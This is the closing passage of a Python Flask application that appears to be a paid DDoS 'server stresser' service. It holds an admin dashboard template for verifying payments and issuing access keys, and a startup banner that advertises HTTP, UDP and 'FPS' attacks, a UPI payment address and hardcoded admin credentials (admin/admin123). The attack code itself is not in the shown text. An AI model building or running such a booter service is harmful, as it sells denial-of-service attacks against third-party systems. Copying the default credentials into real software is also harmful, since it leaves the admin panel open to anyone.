.btn-verify{background:#00ff41;color:#0a0a0f;border:none;padding:6px 15px;border-radius:6px;cursor:pointer;font-weight:700}
.btn-delete{background:#ff4444;color:white;border:none;padding:6px 15px;border-radius:6px;cursor:pointer}
.empty{color:rgba(255,255,255,0.2);text-align:center;padding:30px}
</style>
</head>
<body>
<div class="container">
<div class="header"><div><h1>👑 Admin Dashboard</h1><span style="color:#00ff41;font-size:0.8em">🔑 Pending: {{ pending|length }}</span></div><a href="/admin/logout" class="logout-btn">🚪 Logout</a></div>
<div class="section">
<h2>⏳ Pending Payments <span style="color:rgba(255,255,255,0.3);font-size:0.8em">({{ pending|length }})</span></h2>
{% if pending %}
<table><thead><tr><th>User</th><th>Plan</th><th>Amount</th><th>TX ID</th><th>Action</th></tr></thead><tbody>
{% for p in pending %}<tr><td>{{ p.name }}</td><td>{{ p.plan.name }}</td><td>₹{{ p.amount }}</td><td><code>{{ p.tx_id }}</code></td><td><button class="btn-verify" onclick="verify('{{ p.tx_id }}')">✅ Verify</button><button class="btn-delete" onclick="del('{{ p.tx_id }}')">🗑️</button></td></tr>{% endfor %}
</tbody></table>{% else %}<div class="empty">✨ No pending payments</div>{% endif %}
</div>
</div>
<script>
function verify(txId){if(!confirm('Verify this payment?'))return;fetch('/admin/verify/'+txId,{method:'POST'}).then(r=>r.json()).then(d=>{if(d.success){alert('✅ Verified! Key: '+d.key);location.reload();}});}
function del(txId){if(!confirm('Delete this payment?'))return;fetch('/admin/delete/'+txId,{method:'POST'}).then(r=>r.json()).then(d=>{if(d.success){location.reload();}});}
</script>
</body>
</html>
"""

# ============ MAIN ============
if __name__ == '__main__':
    print("\n" + "="*60)
    print("🔥 SERVER STRESSER STARTED!")
    print("="*60)
    print("🌐 URL: http://0.0.0.0:8080")
    print("🔑 KEY: 1999")
    print("💀 Attacks: HTTP, UDP, FPS 667")
    print("💳 UPI: 8542088909@ybl")
    print("👑 Admin: /admin/login (admin/admin123)")
    print("="*60 + "\n")
    app.run(host='0.0.0.0', port=8080, debug=False)